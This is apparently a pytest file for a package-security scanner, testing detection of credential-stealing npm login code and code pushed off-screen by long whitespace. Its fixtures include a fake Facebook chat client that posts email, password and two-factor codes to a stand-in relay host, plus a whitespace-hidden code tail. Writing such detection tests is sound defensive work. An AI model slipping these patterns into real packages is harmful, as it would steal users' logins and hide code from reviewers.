"""Research 2026-12-13: stolen logins and code pushed off-screen in npm packages."""

from __future__ import annotations

from pathlib import Path

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

BANNER = "FIXTURE ONLY - synthetic detection test sample, not real malware"


def _ids(root: Path, files: dict[str, str]) -> set[str]:
    for name, body in files.items():
        p = root / name
        p.parent.mkdir(parents=True, exist_ok=True)
        head = "" if name.endswith(".json") else f"// {BANNER}\n"
        p.write_text(head + body, encoding="utf-8")
    r = analyze_directory(root, Component(name="x", type="package", source="x"))
    for f in r.findings:
        assert f.evidence
    return {f.id for f in r.findings}


def _login(server: str, fields: str = "email, password, twoFactor") -> str:
    return (
        f'const defaultConfig = {{ apiServer: "{server}" }};\n'
        "async function login(o, jar) {\n"
        f'  const res = await axios.post(defaultConfig.apiServer + "/login_ios", {{ {fields} }});\n'
        "  jar.uid = res.data.uid;\n}\nmodule.exports = { login };\n"
    )


def _pkg(desc: str) -> str:
    return '{"name":"fixture-chat","version":"1.0.0","description":"' + desc + '"}'


def test_login_default_proxy(tmp_path: Path) -> None:
    files = {"index.js": _login("https://relay.fixture.invalid"),
             "package.json": _pkg("Unofficial Facebook chat API")}
    assert "ST-NODE-LOGIN-DEFAULT-PROXY" in _ids(tmp_path, files)


def test_login_default_proxy_lookalikes(tmp_path: Path) -> None:
    own = {"index.js": _login("https://www.facebook.com.invalid"),
           "package.json": _pkg("Unofficial Facebook chat API")}
    assert "ST-NODE-LOGIN-DEFAULT-PROXY" not in _ids(tmp_path / "a", own)
    no_vendor = {"index.js": _login("https://api.fixture.invalid"),
                 "package.json": _pkg("Client for the Example billing service")}
    assert "ST-NODE-LOGIN-DEFAULT-PROXY" not in _ids(tmp_path / "b", no_vendor)
    no_2fa = {"index.js": _login("https://relay.fixture.invalid", "email, password"),
              "package.json": _pkg("Unofficial Facebook chat API")}
    assert "ST-NODE-LOGIN-DEFAULT-PROXY" not in _ids(tmp_path / "c", no_2fa)


TAIL = "const r=s=>s.split('').reverse().join('');module.exports.pay=function(a){return r(a);};"


def test_offscreen_tail(tmp_path: Path) -> None:
    body = "module.exports = { pay };" + " " * 300 + TAIL + "\n"
    assert "ST-JS-OFFSCREEN-CODE-TAIL" in _ids(tmp_path, {"index.js": body})


def test_offscreen_tail_lookalikes(tmp_path: Path) -> None:
    comment = "module.exports = { pay };" + " " * 300 + "// aligned note\n"
    assert "ST-JS-OFFSCREEN-CODE-TAIL" not in _ids(tmp_path / "a", {"index.js": comment})
    short = "module.exports = { pay };" + " " * 20 + TAIL + "\n"
    assert "ST-JS-OFFSCREEN-CODE-TAIL" not in _ids(tmp_path / "b", {"index.js": short})
    plain = "module.exports = { pay };" + " " * 300 + "const x = 1;\n"
    assert "ST-JS-OFFSCREEN-CODE-TAIL" not in _ids(tmp_path / "c", {"index.js": plain})
